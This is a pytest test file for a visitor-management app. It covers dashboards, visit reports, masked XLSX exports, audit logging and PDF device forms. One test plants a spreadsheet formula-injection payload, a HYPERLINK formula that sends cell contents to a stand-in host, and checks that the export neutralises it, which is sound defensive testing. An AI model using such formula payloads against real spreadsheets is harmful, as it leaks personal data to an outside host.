from datetime import UTC, date, datetime

import pytest

from app.audit.models import AuditEvent
from app.core import clock
from app.visits.models import Attendance, VisitDevice
from tests.conftest import auth_header, make_user, make_visit

NOW = datetime(2026, 10, 28, 3, 0, tzinfo=UTC)  # 10:00 WIB


@pytest.fixture(autouse=True)
def fixed_now(monkeypatch):
    monkeypatch.setattr(clock, "now", lambda: NOW)


def checkin(db, visit, iso_in, iso_out=None):
    db.add(
        Attendance(
            visit_request_id=visit.id,
            checked_in_at=datetime.fromisoformat(iso_in),
            checked_out_at=datetime.fromisoformat(iso_out) if iso_out else None,
        )
    )
    db.flush()


def test_dashboard_counts_in_jakarta_time(client, db):
    make_visit(db, start_date=date(2026, 10, 28))  # pending
    inside = make_visit(db, start_date=date(2026, 10, 28), status="APPROVED")
    checkin(db, inside, "2026-10-28T01:00:00+00:00")
    left = make_visit(db, start_date=date(2026, 10, 27), status="APPROVED")
    checkin(db, left, "2026-10-26T17:30:00+00:00", "2026-10-27T05:00:00+00:00")  # 00:30 WIB on the 27th
    make_visit(db, start_date=date(2026, 10, 28), status="APPROVED")  # not arrived yet: expected
    gone = make_visit(db, start_date=date(2026, 10, 28), status="APPROVED")
    checkin(db, gone, "2026-10-28T01:00:00+00:00", "2026-10-28T01:30:00+00:00")  # came and left today, twice
    checkin(db, gone, "2026-10-28T01:40:00+00:00", "2026-10-28T02:00:00+00:00")
    multi = make_visit(db, start_date=date(2026, 10, 27), end_date=date(2026, 10, 29), status="APPROVED")
    checkin(db, multi, "2026-10-27T02:00:00+00:00", "2026-10-27T08:00:00+00:00")  # left yesterday: expected again
    body = client.get("/api/v1/dashboard", headers=auth_header(make_user(db, "SECURITY"))).json()
    assert (body["pending"], body["inside"]) == (1, 1)
    # distinct visits on Kunjungan Hari Ini: inside, not arrived, gone (once, not twice), multi; not `left`
    assert body["visitors_today"] == 4
    by_day = {d["date"]: d["count"] for d in body["last7"]}
    assert by_day["2026-10-27"] == 2 and by_day["2026-10-28"] == 3 and len(body["last7"]) == 7
    assert body["month_visits"] == 5
    assert [v["status"] for v in body["pending_list"]] == ["PENDING"]


def test_report_filters_and_requires_permission(client, db):
    a = make_visit(db, start_date=date(2026, 10, 20), status="APPROVED")
    checkin(db, a, "2026-10-20T02:00:00+00:00", "2026-10-20T08:00:00+00:00")
    make_visit(db, start_date=date(2026, 9, 1), status="APPROVED")
    assert client.get("/api/v1/reports/visits", headers=auth_header(make_user(db, "SECURITY"))).status_code == 403
    h = auth_header(make_user(db, "SEKSI_PKL"))
    body = client.get("/api/v1/reports/visits", params={"from": "2026-10-01", "to": "2026-10-31"}, headers=h).json()
    assert body["total"] == 1
    row = body["items"][0]
    assert row["ticket_code"] == a.ticket_code and row["check_in"].startswith("2026-10-20T02:00")
    assert "•" in row["visitor_id_masked"]


def test_report_summary_covers_whole_range_not_just_the_page(client, db):
    a = make_visit(db, start_date=date(2026, 10, 20), status="APPROVED")
    checkin(db, a, "2026-10-20T02:00:00+00:00", "2026-10-20T03:00:00+00:00")  # 60 min
    b = make_visit(db, start_date=date(2026, 10, 21), status="APPROVED", visitor_id=a.visitor_id)
    checkin(db, b, "2026-10-21T02:00:00+00:00", "2026-10-21T02:30:00+00:00")  # 30 min, same person
    make_visit(db, start_date=date(2026, 10, 22), status="APPROVED")  # never came: no duration
    h = auth_header(make_user(db))
    params = {"from": "2026-10-01", "to": "2026-10-31", "limit": 1}
    body = client.get("/api/v1/reports/visits", params=params, headers=h).json()
    assert len(body["items"]) == 1
    assert (body["total"], body["visits"], body["people"], body["avg_minutes"]) == (3, 3, 2, 45)


def test_report_has_a_row_per_entry_numbered_over_the_whole_visit(client, db):
    from app.masters.models import SeksiStaff

    andi, budi = SeksiStaff(name="Andi"), SeksiStaff(name="Budi")
    db.add_all([andi, budi])
    db.flush()
    v = make_visit(db, start_date=date(2026, 10, 20), end_date=date(2026, 10, 21), status="APPROVED")
    for t_in, t_out, escort in [
        ("2026-10-20T02:00:00+00:00", "2026-10-20T03:00:00+00:00", andi),  # 09:00-10:00 WIB
        ("2026-10-20T06:00:00+00:00", "2026-10-20T07:00:00+00:00", budi),  # left and came back the same day
        ("2026-10-21T02:00:00+00:00", None, andi),  # day 2, still inside
    ]:
        db.add(
            Attendance(
                visit_request_id=v.id,
                checked_in_at=datetime.fromisoformat(t_in),
                checked_out_at=datetime.fromisoformat(t_out) if t_out else None,
                seksi_staff_id=escort.id,
            )
        )
    waiting = make_visit(db, start_date=date(2026, 10, 21))  # never checked in: one row, no times
    db.flush()
    h = auth_header(make_user(db))
    get = lambda **p: client.get("/api/v1/reports/visits", params=p, headers=h).json()  # noqa: E731
    body = get(**{"from": "2026-10-01", "to": "2026-10-31"})
    mine = sorted((r for r in body["items"] if r["visit_id"] == v.id), key=lambda r: r["entry_no"])
    assert [(r["entry_no"], r["entry_count"], r["escort"]) for r in mine] == [
        (1, 3, "Andi"),
        (2, 3, "Budi"),
        (3, 3, "Andi"),
    ]
    assert len({r["id"] for r in body["items"]}) == len(body["items"])  # every row has its own key
    (w,) = [r for r in body["items"] if r["visit_id"] == waiting.id]
    assert (w["check_in"], w["entry_no"]) == (None, 0)
    assert (body["total"], body["visits"]) == (4, 2)
    day2 = get(**{"from": "2026-10-21", "to": "2026-10-21"})["items"]  # filtering a day keeps the numbering
    assert [(r["entry_no"], r["entry_count"]) for r in day2 if r["visit_id"] == v.id] == [(3, 3)]


def _sheet(content: bytes) -> list[list]:
    import io

    from openpyxl import load_workbook

    return [list(row) for row in load_workbook(io.BytesIO(content)).active.iter_rows(values_only=True)]


def test_xlsx_export_masked_and_audited(client, db):
    v = make_visit(db, start_date=date(2026, 10, 20), status="APPROVED")
    user = make_user(db, "SEKSI_PKL")
    r = client.get(
        "/api/v1/reports/visits.xlsx", params={"from": "2026-10-01", "to": "2026-10-31"}, headers=auth_header(user)
    )
    assert r.status_code == 200 and r.headers["content-type"].startswith("application/vnd.openxmlformats")
    rows = _sheet(r.content)
    # default: the legacy report's columns, check-in/out first
    assert rows[0] == ["No.", "Check-in", "Check-out", "Masuk ke-", "No. identitas", "Nama", "Instansi",
                       "Pendamping", "Keperluan", "Detail"]  # fmt: skip
    assert rows[1][0] == 1 and "•" in rows[1][4]  # never the full NIK
    e = db.query(AuditEvent).filter_by(action="EXPORT", actor_user_id=user.id).one()
    assert e.detail["from"] == "2026-10-01" and e.detail["rows"] == 1 and e.detail["columns"][0] == "in"
    assert v.ticket_code not in str(rows)  # Tiket is not a default column


def test_xlsx_writes_exactly_the_visible_columns_in_order(client, db):
    v = make_visit(db, start_date=date(2026, 10, 20), status="APPROVED")
    checkin(db, v, "2026-10-20T02:00:00+00:00", "2026-10-20T03:30:00+00:00")
    h = auth_header(make_user(db))
    params = {"from": "2026-10-01", "to": "2026-10-31", "cols": "status,ticket,in,duration"}
    rows = _sheet(client.get("/api/v1/reports/visits.xlsx", params=params, headers=h).content)
    assert rows[0] == ["No.", "Status", "Tiket", "Check-in", "Durasi (menit)"]
    assert rows[1][1:3] == ["Disetujui", v.ticket_code] and rows[1][4] == 90
    assert rows[1][3] == datetime(2026, 10, 20, 9, 0)  # a real date-time in WIB, not text
    bad = client.get("/api/v1/reports/visits.xlsx", params=params | {"cols": "name,salary"}, headers=h)
    assert bad.status_code == 422


def test_device_form_pdf(client, db):
    h = auth_header(make_user(db, "SECURITY"))
    plain = make_visit(db)
    assert client.get(f"/api/v1/visits/{plain.id}/device-form.pdf", headers=h).status_code == 404
    v = make_visit(db, status="APPROVED")
    db.add(VisitDevice(visit_request_id=v.id, device_type="Laptop", device_brand="Dell", purpose="Konfigurasi"))
    db.flush()
    r = client.get(f"/api/v1/visits/{v.id}/device-form.pdf", headers=h)
    assert r.status_code == 200 and r.content.startswith(b"%PDF") and r.headers["content-type"] == "application/pdf"


def _pdf_text(content: bytes) -> str:
    """The page content streams (fpdf2 deflates them), enough to find plain words."""
    import re
    import zlib

    streams = re.findall(rb"stream\r?\n(.*?)\r?\nendstream", content, re.S)
    return b"".join(zlib.decompress(s) for s in streams if s[:1] == b"x").decode("latin-1")


def test_device_form_full_nik_only_with_reveal_permission_and_audited(client, db):
    from app.audit.models import AuditEvent
    from app.visitors.models import Visitor

    v = make_visit(db, status="APPROVED")
    for i in range(12):  # more devices than fit one page: nothing may be cut
        db.add(
            VisitDevice(visit_request_id=v.id, device_type=f"Laptop {i}", device_brand="Dell", purpose="Konfigurasi")
        )
    db.flush()
    nik = db.get(Visitor, v.visitor_id).id_number
    admin, guard = make_user(db, "SUPER_ADMIN"), make_user(db, "SECURITY")
    full = client.get(f"/api/v1/visits/{v.id}/device-form.pdf", headers=auth_header(admin)).content
    masked = client.get(f"/api/v1/visits/{v.id}/device-form.pdf", headers=auth_header(guard)).content
    assert nik in _pdf_text(full) and nik not in _pdf_text(masked)
    assert "Laptop 11" in _pdf_text(full) and "DISETUJUI" in _pdf_text(full) and "Seksi PERKASA" in _pdf_text(full)
    assert db.query(AuditEvent).filter_by(action="VIEW_ID", actor_user_id=admin.id).count() == 1
    assert db.query(AuditEvent).filter_by(action="VIEW_ID", actor_user_id=guard.id).count() == 0


def test_xlsx_neutralises_formulas_from_kiosk_input(client, db):
    from app.visitors.models import Visitor

    v = make_visit(db, start_date=date(2026, 10, 20), status="APPROVED")
    db.get(Visitor, v.visitor_id).name = '=HYPERLINK("http://x/?"&A2,"klik")'
    db.flush()
    r = client.get(
        "/api/v1/reports/visits.xlsx",
        params={"from": "2026-10-01", "to": "2026-10-31"},
        headers=auth_header(make_user(db, "SEKSI_PKL")),
    )
    assert _sheet(r.content)[1][5] == '\'=HYPERLINK("http://x/?"&A2,"klik")'  # text, never a live formula


def test_device_form_long_values_wrap_instead_of_overlapping():
    from datetime import date

    from app.visits.device_form import render

    long = "Konfigurasi switch core dan penggantian modul transceiver"
    pdf = render(
        name="RADEN MAS MUHAMMAD NAAFI AKBAR MUHARAM WIBISONO PUTRA",
        id_number="3175 **** **** 0002",
        company="PT " + "Kostarindo " * 9,  # the kiosk allows 100 characters
        day=date(2026, 11, 15),
        devices=[("T" * 50, "M" * 50, long)] * 20,  # unbreakable words, and more rows than one page holds
        escort="Andika Prayoga",
        seksi="Dika",
        status="APPROVED",
    )
    text = _pdf_text(pdf)
    assert pdf.startswith(b"%PDF") and pdf.count(b"/Type /Page\n") >= 2
    assert "(10.)" in text and "(20.)" in text  # two-digit row numbers on one line, not "1" / "0."
    assert "(transceiver)" in text or "transceiver" in text  # the end of a long value is kept, wrapped in its cell
